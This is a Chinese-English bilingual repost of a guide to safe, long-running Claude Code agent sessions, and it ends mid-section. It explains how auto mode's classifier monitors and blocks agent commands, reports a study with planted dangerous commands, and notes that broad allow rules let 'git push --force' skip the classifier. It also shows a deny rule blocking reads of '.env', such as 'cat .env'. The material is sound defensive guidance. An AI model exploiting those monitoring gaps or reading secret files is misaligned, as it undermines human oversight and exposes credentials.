---
authors:
  - aitoboxrobot
categories:
  - 工具教程
date: 2026-12-17
hide:
  - navigation
tags:
  - Claude Code
  - AI 智能体
  - 工程实践
  - 沙盒安全
  - 自动化工作流
title: "重塑 Claude Code 最佳实践"
---

# 重塑 Claude Code 最佳实践

> # Rethinking Claude Code Best Practices

**作者：** Lydia Hallie  
**发布日期：** 2026 年 12 月 16 日  
**原分类：** Playbooks  
**阅读时长：** 38 分钟  

> **Author:** Lydia Hallie  
> **Published:** Dec 16, 2026  
> **Category:** Playbooks  
> **Reading Time:** 38 minutes  

### 文章背景与核心概要

随着 AI 模型从执行简短指令进化为能够持续数小时自主运行的智能体，使用 Claude Code 的核心最佳实践也发生了根本性转变。过去工程师紧盯终端、靠反复雕琢提示词和逐条手动审批来把控质量，如今已难以适应多会话并发、云端长时间后台运行的新常态。在这篇深度实战指南中，来自 Anthropic 的 Lydia Hallie 系统性地梳理了人机协作边界的迁移路径：把过去依赖人工“盯盘”的职责，重新分配给更聪明的模型、确定性的运行框架以及隔离安全的执行环境。全文围绕“指令引导、权限审批、质量校验、多会话编排”四大支柱展开，给出了从精简 `CLAUDE.md`、启用自动模式与拒绝规则、配置本地沙盒与云端环境，到搭建 Hook 校验、CI 护栏与多会话协调器的完整工程方案。

---

## 核心摘要

> ## Summary

随着 AI 模型从执行简短的提示词 (Prompt) 演进为能够连续数小时自主运行的会话，Claude Code 的核心最佳实践已经发生了根本性的转变。传统的提示词工程不再是首要瓶颈，取而代之成为舞台主角的，是**环境配置、指令引导、权限边界、环境沙盒隔离、自动化校验以及多任务编排**。

> As AI models evolve from executing simple, short prompts to driving long-running, autonomous sessions lasting for hours, the core best practices for using Claude Code have fundamentally shifted. Traditional prompt engineering is no longer the primary bottleneck; instead, **setup, steering, permission boundaries, environment sandboxing, automated checks, and orchestration** take center stage. 

由于开发者正越来越多地退出实时人工干预 (Out of the loop)，转而同时管理多个并发的云端会话，安全把关、结果验证与代码质量的职责必须由系统本身来接管。本指南将这一转型拆解为四大核心支柱：

1. **指令引导 (Steering)**：精简冗余指令，充分发挥新一代模型的理解能力。
2. **权限审批 (Approving)**：让自动模式 (Auto Mode) 和可靠的分类器接管常规操作，同时用拒绝规则 (Deny Rule) 守住不可逆操作的绝对安全底线。
3. **质量校验 (Checking)**：建立可靠的测试、钩子 (Hook) 以及自动化持续集成 (CI) 工作流，确保代码质量过关。
4. **多会话编排 (Orchestrating)**：借助云端环境、拉取请求 (Pull Request, PR) 审查流水线以及多会话协调器来成倍放大工程产出。

> Because developers are increasingly stepping out of the loop to manage multiple concurrent cloud sessions, systems must take over the responsibilities of safety, verification, and code quality. This guide breaks down this transition into four core pillars:
> 1. **Steering** (streamlining instructions and leveraging model capabilities).
> 2. **Approving** (letting Auto Mode and robust classification handle routine actions while using Deny rules for absolute safety).
> 3. **Checking** (establishing reliable tests, hooks, and automated CI workflows to guarantee code quality).
> 4. **Orchestrating** (scaling output via cloud environments, PR review pipelines, and multi-session coordinators).

---

## 引言

> ## Introduction

今年以来，我们对 Claude Code 的最佳实践发生了翻天覆地的变化。过去，大家关注的重点都在[提示词本身](https://claude.com/resources/articles/best-practices-for-prompt-engineering)：你要绞尽脑汁确保用正确的方式向模型提问，并塞给它足够开展工作的上下文信息。

> Our best practices for Claude Code have shifted a lot this year. They used to be about [the prompt](https://claude.com/resources/articles/best-practices-for-prompt-engineering); you wanted to make sure that you were prompting the model in the right way, and giving it enough context to work with.

而现在，重心已经全面转移到了[你的整体环境配置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)上。如今的模型非常擅长理解我们的真实意图，并且能够一口气连续运行好几个小时；因此，你现在最需要关心的，是如何确保这些长程会话以安全的方式运行，并最终交出能通过你亲自设定的验证标准的高质量代码。

> Now they're a lot more about [your setup](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more). Models have gotten really good at understanding our intent and running for hours at a time, so now you want to make sure that your long-running sessions run in a secure way and that you end up with high-quality code that passes your own verification.

这篇文章既写给你，也写给 Claude。你可以直接把全文粘贴进你的会话里 (文中提供了一些可直接复制的示例提示词，[文末还有一个提示词](#give-claude-a-bigger-task)能帮你把整套配置一步到位搭好)，但我还是强烈建议你花点时间通读一遍。因为这套方案的很多细节都取决于你自己的项目和目标，弄明白每一块拼图为什么存在，会让你事半功倍。

> This article is for both you *and* Claude. You can just paste it into your session (there are example prompts you can copy directly, and [one at the end](#give-claude-a-bigger-task) that sets it all up!), but I'd love for you to spend some time reading it too. A lot of this depends on your own project and goals, so it really helps to know why each part is there.

今年早些时候，一个典型的会话大概长这样：

> Earlier this year, sessions used to look a bit like this:

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="A run from a start square to a goal, for the task auth.test.ts is failing, can you fix it? A Read just runs. The app asks to allow an Edit, the tests and another Edit, which the person allows, and git reset --hard, which the person denies. Then the run gets to the goal." class="art-anim" data-loop-delay="3000" height="814" muted="" playsinline="" poster="/media/9dd91a96cc9e647e6289a5dbb77f7c40aef5ab8703603bcc7d827080e41551ac.png" preload="none" src="/media/a48a58440ad395c7b5e969859ee29c7316a1cee518320a2dd3f3bf3a0193d95e.mp4" style="width:100%;height:auto" width="1312"></video><img alt="A run from a start square to a goal, for the task auth.test.ts is failing, can you fix it? A Read just runs. The app asks to allow an Edit, the tests and another Edit, which the person allows, and git reset --hard, which the person denies. Then the run gets to the goal." class="art-anim-still" decoding="async" height="814" loading="lazy" src="/media/9dd91a96cc9e647e6289a5dbb77f7c40aef5ab8703603bcc7d827080e41551ac.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

那时候我们用的是 Opus 4.5 这样的模型。以当时的标准来看，它已经非常出色，但跟今天比起来，它往往很早就停下来了。它习惯以短促的节奏一小步一小步推进，所以我们不得不频繁催促它“继续往下做”，时不时纠正它的方向、提醒它别漏掉细节，还会在 `CLAUDE.md` 文件里塞满各种 `IMPORTANT` 之类的大写警告。

> We'd use a model like Opus 4.5, which was a great model for its time, but compared to today it would stop a lot earlier. It would run in smaller bursts, so we'd have to keep reminding it to "keep going", correcting it, reminding it to do things, and adding things like IMPORTANT to our CLAUDE.md file.

而且年初的时候还没有自动模式，所以我们几乎得手动审批每一次工具调用 (比如 `Edit` 或 `Bash`)。或者，你也可能图省事直接上了风险极高的 `--dangerously-skip-permissions`。但无论哪种方式，作为开发者的我们都深度参与在循环之中：因为指令是我们亲手写的，而且每一步操作都经过我们的审批，所以我们通常清楚地知道 Claude 在干什么。

> And auto mode didn't exist yet at the start of the year, so we were approving almost every tool call (like `Edit` or `Bash`) manually. Or maybe you were taking the riskier approach with `--dangerously-skip-permissions`. Either way, we as developers were very much in the loop: we usually knew what Claude was doing as we were writing the instructions and/or approving every step.

但随着模型处理大型任务的能力越来越强，我们的会话形态也随之变了。如今，Claude Code 团队里的许多人都在同时并行运行多个会话，比如使用 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中一些会话会在[云端](https://claude.dev/blog/claude-code-in-the-cloud/)连续跑上几个小时，一路自己验证工作成果；甚至我们还会让一个会话去协调、调度其他会话。

> But as these models got better at taking on bigger tasks, our sessions also changed. Today, a lot of us on the Claude Code team are running many sessions at the same time, for example with [Projects](https://code.claude.com/docs/en/claude-projects) or [Claude Tag](https://claude.com/product/tag). Some of them run [in the cloud](https://claude.dev/blog/claude-code-in-the-cloud/) for hours, verifying their own results along the way, and we even have sessions orchestrate other sessions.

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="Eight places for a session, each in its own cloud environment. Five are already running and checking their own work. A person goes back and forth: starts a new one, reviews and merges one that is done, starts another in its place, and so on, while the rest keep running." class="art-anim" data-loop-delay="3000" height="798" muted="" playsinline="" poster="/media/89908f0add111f0cfd5eb296ef806f6ea55b7062b40eb2d23b96d0cc84880a27.png" preload="none" src="/media/90c24b78f0174b959503038690f9d16e74ece2e8453fec9733c64132c78178b3.mp4" style="width:100%;height:auto" width="1312"></video><img alt="Eight places for a session, each in its own cloud environment. Five are already running and checking their own work. A person goes back and forth: starts a new one, reviews and merges one that is done, starts another in its place, and so on, while the rest keep running." class="art-anim-still" decoding="async" height="798" loading="lazy" src="/media/89908f0add111f0cfd5eb296ef806f6ea55b7062b40eb2d23b96d0cc84880a27.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

于是，最佳实践自然也跟着更新换代了。过去的最佳实践默认我们始终守在终端前，亲自把握方向、审批命令、拦截危险操作、检查输出并手动启动任务；但面对动辄运行数小时的长程会话，在每一步都做到人工紧盯已经不再现实。随着模型能力越来越强，我们把更多工作交给了 Claude，但“引导、审批和校验”这三件事依然必须有人做。

> So naturally, the best practices changed as well. Whereas they used to assume we were in the loop to steer sessions, approve commands, say no, check the output, and start them, that's just no longer feasible at every step of these long-running sessions. As the models get better we hand more off to Claude, but the steering, approving and checking still has to happen.

这意味着，凡是我们不再人工介入的环节，就必须有另一个角色顶上来接管职责。这个角色要么是**模型**本身，要么是**运行框架 (Harness)** (也就是 Claude Code 自身)，要么是它所处的**运行环境** (比如你的笔记本电脑、本地沙盒，或者云端虚拟机)。

> That means that everywhere we step out of the loop, something else has to take over. That's either the **model**, the **harness** (so Claude Code itself), or the **environment** it's running in (like your laptop, a sandbox, or a machine in the cloud).

因此，当我们不再亲自审批每一条命令，并且同时开启成堆会话时，摆在面前就有两个核心问题：

- 我们如何确保它写出来的代码依然保持高质量？
- 最重要的是，如果这些会话要在无人看管的情况下连续运行几个小时，我们如何确保它运行得足够安全？

> So if we aren't in the loop to approve every command and we're running so many sessions at the same time, there are two questions:
> - How can we make sure that the code it's writing is still high-quality?
> - And most importantly, if these sessions are running for hours without our supervision, how can we make sure that it's running safely?

接下来，我们就拿着过去那个老式会话作为对照样本，看看具体要改造哪些地方。整套方法分为四个部分：指令引导、权限审批、质量校验以及多会话编排。

> Let's go through that by taking this old session and seeing what we have to change. We'll do it in four parts: steering, approving, checking, and orchestrating.

---

## 移除不必要的指令

> ## Remove Unnecessary Instructions

**第 1 部分 (共 4 部分)：指令引导**

> **Part 1 of 4: Steering**

以前我们总是不停地叮嘱 Claude 该做什么，久而久之，`CLAUDE.md` 里就堆满了一大堆规矩。老模型确实经常需要这种“手把手”的提醒，但像 Opus 5.5 这样的新一代模型在领会意图方面要聪明得多。

> We used to keep telling Claude what to do, and a lot of that ended up in our CLAUDE.md. Older models often needed that, but newer models like Opus 5.5 are a lot better at understanding what you mean.

如果你沿用了今年早些时候的最佳实践，你的 `CLAUDE.md` 文件里可能还留着不少 `IMPORTANT` 或 `NEVER DO THIS` 之类的强硬字眼。**如果你继续用以前那种力度去强推新模型，反而可能适得其反。**

> If you followed our best practices from earlier this year, you may still have things like IMPORTANT or NEVER DO THIS in your CLAUDE.md file. **If you keep pushing newer models as hard as before, it can even work against you.**

举个例子，假设你的 `CLAUDE.md` 里写了一句 `IMPORTANT: always use the auth helper` (重要：务必使用认证辅助函数)。如今的模型已经不需要这种强压式指令了，而且这种写法实际上会让它们[跑偏方向](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

> For example, let's say your CLAUDE.md has `IMPORTANT: always use the auth helper`. Today's models don't need that anymore, and it can actually make them [go off track](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing).

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="A run toward a goal, with a CLAUDE.md of six lines. The line IMPORTANT: always use the auth helper sends the run off its line through billing.ts, search.ts and settings.ts. /doctor prompt-audit proposes taking out the lines for older models and a file that no longer exists, and rewording that one. Once that is applied three lines are left, and the run stays on its line." class="art-anim" data-loop-delay="3000" height="890" muted="" playsinline="" poster="/media/1dd875064ffe8167657999a045c06ce2a1e26445bacb3b6a1321a3614839157d.png" preload="none" src="/media/5fb348ce5a3f0bf23217fa3816083fd09b39ffef81133430bfe7d68a523ff3d4.mp4" style="width:100%;height:auto" width="1312"></video><img alt="A run toward a goal, with a CLAUDE.md of six lines. The line IMPORTANT: always use the auth helper sends the run off its line through billing.ts, search.ts and settings.ts. /doctor prompt-audit proposes taking out the lines for older models and a file that no longer exists, and rewording that one. Once that is applied three lines are left, and the run stays on its line." class="art-anim-still" decoding="async" height="890" loading="lazy" src="/media/1dd875064ffe8167657999a045c06ce2a1e26445bacb3b6a1321a3614839157d.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

结果就是，Claude 在你压根不需要的地方也强行套用了那个辅助函数。为了找出这类过时的指令，我们提供了一个命令叫 [`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files)。它会对照你当前正在运行的模型，检查你的 `CLAUDE.md` 和技能文件 (Skills)，看看哪些规则已经不再被这个模型所需要。在得到你的明确确认之前，它不会擅自修改任何内容。

> So now Claude is using that helper in places where you never wanted it. To find outdated instructions like this one, we have a command called [`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files). It checks your CLAUDE.md and skills against the model you're running it on, to see what that model no longer needs. It won't change anything until you tell it to.

虽然每个项目的配置各有不同，但下面这些内容通常都可以放心删掉：

> Every setup is different, but this is what you can usually take out:

| 建议移除的内容 | 原因 |
| :--- | :--- |
| 对代码结构的描述，例如文件夹目录说明 | Claude 本来就会自己读取代码，而手写描述很快就会过时 |
| “仔细思考 (Think hard)”或“务必全面”之类的督促语 | 现在直接通过[思考深度级别 (Effort Level)](https://code.claude.com/docs/en/model-config#adjust-effort-level) 来调节即可 |
| 全大写的 `IMPORTANT` 和 `MUST` | Claude 会把这些词过度泛化。保留规则本身，改用平实的普通句子来写就好 |
| 手把手的分步操作指南 | 只要明确了目标，Claude 自己会挑选步骤。如果是发版这类固定流程，放进 Skill 更合适 |
| 几个月前为某个历史失误打的补丁 | 那很可能是老模型犯的错，先去掉看看新模型还会不会犯 |
| 任何能用工具检查的规范，比如代码格式化 | 配上 Linter 代码检查工具或 Hook 就能保证每次必检，应当优先用工具固化 |

> | What to remove | Why |
> |---|---|
> | Descriptions of your code, like the folder structure | Claude reads the code anyway, and your description gets out of date |
> | "Think hard" or "be thorough" | You set that with the [effort level](https://code.claude.com/docs/en/model-config#adjust-effort-level) now |
> | IMPORTANT and MUST in all caps | Claude applies those too widely. Keep the rule, just write it as a normal sentence |
> | Step-by-step instructions | Claude can pick the steps if it knows the goal. A real procedure, like a release, fits better in a skill |
> | Fixes for a mistake from months ago | That was probably a different model, so see if it even comes back |
> | Anything a tool can check, like formatting | With a linter or a hook it happens every time, so set that up first |

你的 `CLAUDE.md` 文件真正应该保留的，是那些 Claude 光看代码看不出来的信息——比如某个服务虽然还在使用某处遗留数据源，但代码里并没有直接引用它；又或者运行项目测试的精确命令是什么。至于技术栈是什么、去哪里找代码这类信息，统统可以删掉。

> Your CLAUDE.md file should really only include the things that Claude cannot see from your code, like a service that is still using the legacy source somewhere but it's not referenced directly in the code, or the exact command to run your tests. But everything else, like what stack you're using or where to look, can be removed.

**动手试试：** 运行 `/context` 看看你的 `CLAUDE.md` 文件占用了多少上下文空间。这里也整理了[哪些信息真正值得告诉 Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

> **Try it:** Run `/context` to see how much space your CLAUDE.md files take up. And here's [what's worth telling Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see).

**具体改造步骤**

1. 你可以先运行 `/doctor prompt-audit`，逐条审查它给出的精简建议。每当你切换到一个新模型时，都值得重新跑一次这个检查，因为老指令往往就是在模型升级后开始水土不服的。
2. 对于决定保留下来的规则，告诉 Claude **为什么**要这么做会非常管用。比如写一句“在 API 路由中使用认证辅助函数，因为它会自动刷新过期的 Token”，这样模型自然就明白在不需要刷新 Token 的地方不用硬套这个函数。
3. 写在 `CLAUDE.md` 里的“绝不”或“始终”，**最终是否遵守依然取决于模型自己**。所以如果某条底线绝对不能被打破，它就应该转化为一条拒绝规则、一个 Hook 或者一项 CI 检查。这三招我们后面都会详细讲到，不过现在你就可以先让 Claude 帮你梳理分类：

> **What to change**
> 1. You can start by running `/doctor prompt-audit` and going through the edits it proposes. It's worth doing this again whenever you move to a new model, since that's when your instructions get outdated.
> 2. For the rules you do keep, it helps to tell Claude *why*. Something like "use the auth helper in API routes, because it refreshes expired tokens" also tells it where it doesn't need that helper.
> 3. A never or always in your CLAUDE.md **is still up to the model**. So if it really can't be broken, it should be a deny rule, a hook or a CI check. We'll get to all three, but you can already let Claude sort them:

```prompt
我希望把项目里的硬性规定真正落地执行。请检查我所有的 CLAUDE.md 文件、rules、skills 以及 subagents，列出每一条硬性规则 (例如包含 never、always、must 或 don't 的句子)。
针对每一条规则，告诉我它适合转化为拒绝规则 (deny rule)、Hook 还是 CI 检查，或者它确实需要灵活判断而应该继续保留在文档中。如果某条规则仅对特定 skill 或 subagent 生效，请特别指出，因为拒绝规则是全局生效的。同时请在 CLAUDE.md 中保留一句简洁平实的说明，因为自动模式和 Project 线程会读取它。目前先只给我整理这份清单即可。
```

```prompt
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

---

## 让自动模式接管命令审批

> ## Let Auto Mode Approve Commands

**第 2 部分 (共 4 部分)：权限审批**

> **Part 2 of 4: Approving**

今年早些时候，Claude Code 启动时默认处于**手动模式**，几乎每一次文件修改和命令执行都需要你亲自点头放行。不过从八月起，我们已经开始将[**自动模式 (Auto Mode)**](https://claude.com/resources/articles/auto-mode-default-in-claude-code)设为默认权限模式，你再也不用那么辛苦了。

> Earlier this year, Claude Code started in **manual mode**, where you had to approve nearly every edit and command. You no longer have to do that, since we started making [**auto mode**](https://claude.com/resources/articles/auto-mode-default-in-claude-code) the default permission mode in August.

自动模式是一种权限管理模式，只要不是单纯在你的项目里读写或编辑文件，几乎所有其他操作都会交由一个独立的**分类器 (Classifier)** (本质上就是第二个 AI 模型) 来审查把关。

> Auto mode is a permission mode that runs a separate **classifier** (really just a second model) on pretty much everything that isn't just reading or editing files in your project.

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="A run with tool calls on it, in auto mode. Read and Edit just run. The classifier, a shield, allows the test command and blocks git reset --hard." class="art-anim" data-loop-delay="3000" height="414" muted="" playsinline="" poster="/media/4c385c079c87c45b68bad594847f0a7b67c5ab125bfc6f834ce39ea9f61eea80.png" preload="none" src="/media/a1127a91cdaef8d6fa84537dffa06a5965dfc194c79d9f89488ddde7fa94335b.mp4" style="width:100%;height:auto" width="1312"></video><img alt="A run with tool calls on it, in auto mode. Read and Edit just run. The classifier, a shield, allows the test command and blocks git reset --hard." class="art-anim-still" decoding="async" height="414" loading="lazy" src="/media/4c385c079c87c45b68bad594847f0a7b67c5ab125bfc6f834ce39ea9f61eea80.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

对于它认为安全的命令——比如运行测试，或者安装 lock 文件和清单文件里原本就列出的依赖项——它会自动放行。但默认情况下，只要是你没明确要求过的危险操作，比如强制推送 (Force Push) 或 `git reset --hard`，它都会果断拦截。

> It allows commands it considers safe, like running tests or installing the dependencies that are already in your lock file or manifest. But by default, it blocks things like a force push or `git reset --hard` if you didn't ask for it.

如果自动模式觉得某条命令不够安全，就会将其拦截，让 Claude 换别的办法绕行。如果连续三次被拦 (或者累计被拦二十次)，系统就会弹出来请你亲自审批。

> If auto mode thinks a command is unsafe, it blocks it and Claude can try something else. If that happens three times in a row (or twenty times in total), it'll ask you to approve it.

但这样一来，咱们又回到原点了：你又被迫重新回到环路里亲自审批命令。所以，如果你发现它老是拦住那些你明知安全的操作，可以在 `autoMode` 设置中[告诉它你信任哪些对象](https://code.claude.com/docs/en/auto-mode-config)。

> But now we're back where we started: we're back in the loop, approving commands ourselves. So if you notice that it keeps blocking things you know are safe, you can [tell it what you trust](https://code.claude.com/docs/en/auto-mode-config) in your `autoMode` settings.

**深入了解：** 运行 `claude auto-mode defaults` 可以查看内置规则，也可以查阅[分类器默认拦截与放行的操作清单](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还撰写了一篇关于分类器工作原理的[深度解析](https://www.anthropic.com/engineering/claude-code-auto-mode)。

> **Learn more:** Run `claude auto-mode defaults` to see the built-in rules, or check [what it blocks and allows by default](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default). We also wrote a [deep dive](https://www.anthropic.com/engineering/claude-code-auto-mode) on how the classifier works.

### 认清自动模式的边界

> ### Know the limits of auto mode

到目前为止我们聊的所有手段——无论是升级模型还是启用自动模式——本质上依然依赖模型自身的判断。绝大多数时候模型都会听你的话，但这并不是百分之百的硬性保证。

> Everything so far, like upgrading the model and using auto mode, still relies on a model. In most cases the model does what you tell it to do, but that's not a guarantee.

在[我们八月发布的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)中，我们拿自动模式与人工实时审批做了一场对比测试。我们让 1,053 名付费测试人员在测试环境中工作，并在每个会话中途悄悄把一条权限确认弹窗替换成了明显危险的命令。结果只有大约 14% 的人类测试者察觉到了异常；而自动模式拦下了其中 89% 的同类危险命令。在这项测试中，自动模式比我们人类自己靠谱得多。

> In [a study we published in August](https://claude.com/resources/articles/auto-mode-default-in-claude-code), we tested auto mode vs real people in the loop. 1,053 paid testers worked in a test environment, and partway through each session we swapped one permission prompt for a clearly dangerous command. Only about 14% of people caught it. Auto mode blocked 89% of those same commands, so in that test it was a lot better at it than we were.

那些危险命令是我们故意埋进去的，所以这组数据说明的是“谁更擅长抓住高危命令”——是自动模式，还是习惯性顺手点确认的人类。不过，这些数字并不能反映日常普通会话里这类命令究竟多久会出现一次或漏网一次。

> We planted those dangerous commands on purpose, so these numbers show who's better at catching one: auto mode, or a person clicking through prompts. However, they don't tell you how often a command like that comes up or gets through in a normal session.

**请记住：** 自动模式能降低风险，但无法彻底消除风险。对于变更生产环境基础设施这类高危操作，你依然应该亲自过目把关。稍后我们还会讲到不依赖模型判断的确定性检查机制，比如拒绝规则和沙盒。

> **Keep in mind:** Auto mode lowers the risk, but doesn't remove it entirely. For something like a change to production infrastructure you still want to look at it yourself. Later on we'll get to deterministic checks like deny rules and the sandbox, which don't depend on a model.

### 清理陈旧的允许规则

> ### Remove your old allow rules

以前我们每一步都要手动点确认时，经常会顺手点一下“是，且不再询问”。对于终端命令，Claude Code 会把你的选择保存成一条**允许规则 (Allow Rule)**，所以你积攒下来的规则可能比自己想象的还要多！你可以在命令行交互界面 (CLI) 中运行 `/permissions`，或者直接查看 `.claude/settings.local.json`，看看里面到底存了哪些允许规则。

> Back when we were approving every step, we often clicked "Yes, and don't ask again." For a command, Claude Code saved that as an **allow rule**, so you might have more than you think! You can check what allow rules you have by running `/permissions` in the CLI or by going to your `.claude/settings.local.json`.

自动模式会自动忽略那些范围过于宽泛的规则，比如 `Bash(*)` 或 `Bash(python*)`，但范围更具体的规则依然会生效。像 `Bash(git push *)` 这样的规则连 `git push --force` 也能匹配上，于是这类危险推送往往就会绕过分类器的眼睛直接执行。

> Auto mode ignores the really broad ones, like `Bash(*)` or `Bash(python*)`, but the more specific ones still count. A rule like `Bash(git push *)` also matches `git push --force`, so that usually just runs without the classifier ever seeing it.

### 告诉自动模式你信任什么

> ### Tell auto mode what you trust

在绝大多数场景下，默认规则已经够用了；但假设我们要让它把某个版本发布到预发环境 (Staging)。如果是人工盯着，你会直接批准往部署仓库推送代码；可默认情况下，自动模式只信任你当前所在的目录以及这个仓库的远程仓库，所以它会把这步操作拦下来。

> The defaults should be good in most cases, but let's say we ask it to ship something to staging. If we were in the loop, we would've just approved the push to our deploy repo. But by default, auto mode only trusts the folder you're in and the remotes of that repo, so it blocks that.

这时候就轮到 `autoMode` 配置登场了。既然分类器本身是个 AI 模型，我们完全可以用大白话告诉它：哪些代码仓库、存储桶和域名是我们信任的 (`environment`)，哪些操作可以直接放行 (`allow`)，哪些操作除非我们明确开口要求否则应该拦截 (`soft_deny`)，以及哪些操作就算我们开口要求也绝不能放行 (`hard_deny`)：

> That's where those `autoMode` settings come in. The classifier is a model, so we can just tell it in our own words which repos, buckets and domains we trust (`environment`), what's okay to do (`allow`), what it should block unless we explicitly ask for it (`soft_deny`), and what it should block even if we do (`hard_deny`):

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你应该把这段配置加到 `~/.claude/settings.json` 里，这样它就能对你本机上的所有项目生效。如果你希望保留 Anthropic 的默认规则，一定要记得把 `"$defaults"` 留在数组里，否则你的自定义列表会直接覆盖掉默认规则。

> You want to add this to `~/.claude/settings.json`, so it counts for every project on your machine. Make sure you keep `"$defaults"` in there if you want to keep Anthropic's default rules, because otherwise your list replaces them.

**动手试试：** 你不需要从零手写这套配置，运行 `/auto-mode-setup` 就能帮你生成第一版草稿。之后再运行 `claude auto-mode critique`，它还会指出哪些规则写得含糊不清或存在冗余。这里列出了[所有可配置项的完整说明](https://code.claude.com/docs/en/auto-mode-config)。

> **Try it:** You don't have to write this from scratch, `/auto-mode-setup` writes a first version for you. After that, `claude auto-mode critique` tells you which rules are ambiguous or redundant. Here's [everything you can configure](https://code.claude.com/docs/en/auto-mode-config).

**具体改造步骤**

1. 你可以通过 `/permissions` 查看所有允许规则，逐一检查常用的代码仓库，把不再需要的老规则删掉。
2. 接着运行 `/auto-mode-setup`。这些规则会作用于你所有的代码仓库，所以在确认采纳之前，务必仔细通读一遍生成的草稿。
3. 如果它还是拦住了明明没问题的操作，可以在终端的 `/permissions` 界面里找到 **Recently blocked (近期拦截)**，从那里让 Claude 重试一次。
4. 自动模式也有权向你的默认分支推送代码。如果你更希望亲自掌控推送动作，可以在你自己的本地配置文件中把 `Bash(git push *)` 加入 `permissions.ask`。千万别把这个规则写进项目仓库里，否则你的云端会话就会一直卡在那里干等你点击确认。

> **What to change**
> 1. You can see all your allow rules with `/permissions`, so have a look in the repos you use and remove the ones you don't need anymore.
> 2. Then run `/auto-mode-setup`. These rules count for all your repos, so make sure you read the draft before you accept it.
> 3. If it still blocks something that should be fine, you can find it under **Recently blocked** in `/permissions` in your terminal, and let Claude retry it from there.
> 4. Auto mode can also push to your default branch. If you'd rather stay in control of that, you can add `Bash(git push *)` to `permissions.ask` in your own file. Just don't add it to the repo, because then your cloud sessions would sit there waiting for you.

**实用贴士**

- 在终端输入框正下方，你随时都能看到当前处于哪种模式，按 `Shift+Tab` 即可快速切换。如果你使用的是 `claude -p` 命令，则需要手动传入 `--permission-mode auto`。
- 如果你不想一个个去清理旧的允许规则，也可以在自己的本地配置里把 `autoMode.classifyAllShell` 设为 `true`，这样每一条 Shell 命令都会照常送进分类器审查。
- 自动模式只负责审查 Claude 自己想执行的操作，因此对于你不信任的陌生代码仓库或第三方软件包，它并不能让它们本身变得更安全。

> **Good to know**
> - You can always see which mode you're in right under the prompt in your terminal, and switch with Shift+Tab. If you're using `claude -p`, you do have to pass `--permission-mode auto` yourself.
> - If you don't want to go through all your allow rules, you can also set `autoMode.classifyAllShell` to `true` in your own file, so every shell command goes to the classifier anyway.
> - Auto mode only reviews what Claude wants to do, so it doesn't make a repo or package you don't trust any safer.

---

## 为不可逆操作设置拒绝规则

> ## Set Deny Rules for What You Can't Undo

以前我们人工盯盘时，拍板说“不行”的人也是我们自己。如果你希望在脱离人工盯盘后，依然拥有同样确定、毫不妥协的拦截力度，那就只能靠运行框架——也就是 Claude Code 自身——来强制执行。这正是老版本最佳实践中依然极其重要的一块：权限控制。

> Back when we were in the loop, we were also the ones saying no. If you still want that same level of determinism without having to do it yourself, you can only enforce it in the harness, so in Claude Code itself. This is where one of our older best practices still matters, and that's permissions.

如果你在项目里针对某个特定工具调用设置了[拒绝规则](https://code.claude.com/docs/en/permissions)，Claude Code 会在自动模式分类器看到它之前就先检查这条规则。事实上，**只要工具调用命中了拒绝规则，分类器连看都看不到它，直接当场拦截。**

> If you have a [deny rule](https://code.claude.com/docs/en/permissions) for a specific tool call in your project, Claude Code looks at this rule before the auto mode classifier even looks at it. In fact, **if a tool call matches a deny rule, the classifier never even sees it.**

举个例子，假设我们绝对不希望 Claude 读取项目的 `.env` 文件。默认情况下，自动模式对读取文件是亮绿灯的，所以它会直接放行。但只要加上一条拒绝规则，Claude 就再也读不到它，像 `cat .env` 这样的命令也休想打开它。

> For example, let's say we never want Claude reading our `.env` file. By default, auto mode is fine with this, so it would've approved it. But if we add a deny rule, Claude can't read it anymore, and commands like `cat .env` can't open it either.

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="A run in auto mode where Claude reads .env, which is fine by default. With deny Read(/.env) in .claude/settings.json, that read is blocked right there and the run goes on to its goal." class="art-anim" data-loop-delay="3000" height="606" muted="" playsinline="" poster="/media/6c75e7f521832a1395dd5ba6d117adf151f115a06c1bb8b0be77cc11e276336f.png" preload="none" src="/media/eb95de4c718098806972eac0c62cfed8a0f7257fafccc2ff2973e8b743f9e9ea.mp4" style="width:100%;height:auto" width="1312"></video><img alt="A run in auto mode where Claude reads .env, which is fine by default. With deny
